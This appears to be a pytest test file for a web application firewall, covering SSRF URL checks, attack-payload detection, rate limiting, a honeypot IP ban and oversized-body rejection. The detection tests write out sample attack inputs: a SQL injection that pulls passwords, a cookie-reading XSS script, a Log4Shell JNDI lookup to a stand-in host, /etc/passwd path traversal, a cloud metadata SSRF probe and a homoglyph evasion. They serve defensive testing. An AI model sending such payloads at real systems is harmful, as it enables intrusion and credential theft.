import pytest
from backend.security import validate_public_target_url
from waf_shield.rate_limiter import SlidingWindowRateLimiter
from waf_shield.rules import inspect_request_payload

@pytest.mark.parametrize(
    "blocked_url",
    [
        "http://127.0.0",
        "http://localhost/secret",
        "http://169.254.169",
        "http://10.0.0",
        "http://192.168.1",
        "ftp://https://example.com",
    ],
)
def test_ssrf_blocks_private_and_non_http_targets(blocked_url: str):
    with pytest.raises(ValueError):
        validate_public_target_url(blocked_url)

def test_ssrf_allows_valid_public_https_url():
    cleaned = validate_public_target_url("https://example.com")
    assert cleaned == "https://example.com"

@pytest.mark.parametrize(
    ("path", "query", "body", "expected_type"),
    [
        ("/search", "q=1' UNION SELECT username,password FROM users--", "", "SQL_INJECTION"),
        ("/comment", "", "<script>alert(document.cookie)</script>", "XSS_INJECTION"),
        ("/api/render", "tpl={{7*7}}", "", "SSTI_TEMPLATE_INJECTION"),
        ("/login", "", "${jndi:ldap://evil.example/a}", "JNDI_LOG4SHELL"),
        ("/download", "file=../../../../etc/passwd", "", "PATH_TRAVERSAL"),
        ("/redirect", "url=http://169.254.169.254", "", "SSRF_PROBE"),
    ],
)
def test_waf_detects_modern_attack_payloads(path: str, query: str, body: str, expected_type: str):
    match = inspect_request_payload(path=path, query_string=query, headers={}, body_text=body)
    assert match is not None
    assert match.attack_type == expected_type

def test_waf_blocks_unicode_nfkc_homoglyph_evasion():
    fullwidth_sqli = "1＇ UNION SELECT password FROM admin--"
    match = inspect_request_payload(path="/items", query_string=f"id={fullwidth_sqli}", headers={})
    assert match is not None
    assert match.attack_type == "SQL_INJECTION"

def test_waf_allows_benign_traffic():
    match = inspect_request_payload(
        path="/products/security-suite",
        query_string="category=enterprise&page=2",
        headers={"user-agent": "Mozilla/5.0"},
        body_text='{"plan": "pro"}',
    )
    assert match is None

def test_sliding_window_rate_limiter_blocks_burst(monkeypatch):
    from backend.config import get_settings

    monkeypatch.setenv("RATE_LIMIT_REQUESTS", "2")
    monkeypatch.setenv("RATE_LIMIT_WINDOW_SECONDS", "60")
    get_settings.cache_clear()

    limiter = SlidingWindowRateLimiter()
    assert limiter.check_ip("203.0.113.10").allowed is True
    assert limiter.check_ip("203.0.113.10").allowed is True
    blocked = limiter.check_ip("203.0.113.10")
    assert blocked.allowed is False
    assert blocked.retry_after_seconds >= 1

    get_settings.cache_clear()

def test_honeypot_probe_triggers_automatic_ip_ban(client):
    from backend.config import get_settings

    trap_path = next(iter(get_settings().HONEYPOT_PATHS))
    attacker_headers = {"X-Forwarded-For": "198.51.100.42"}
    res1 = client.get(f"/shield{trap_path}", headers=attacker_headers)
    assert res1.status_code == 403
    assert res1.json()["attack_type"] == "HONEYPOT_TRAP"

    res2 = client.get("/shield/index.html", headers=attacker_headers)
    assert res2.status_code == 403
    assert res2.json()["attack_type"] == "BANNED_IP"

def test_waf_rejects_oversized_payload_dos(client):
    oversized_body = "A" * 1_100_000
    res = client.post("/shield/upload", content=oversized_body)
    assert res.status_code == 413
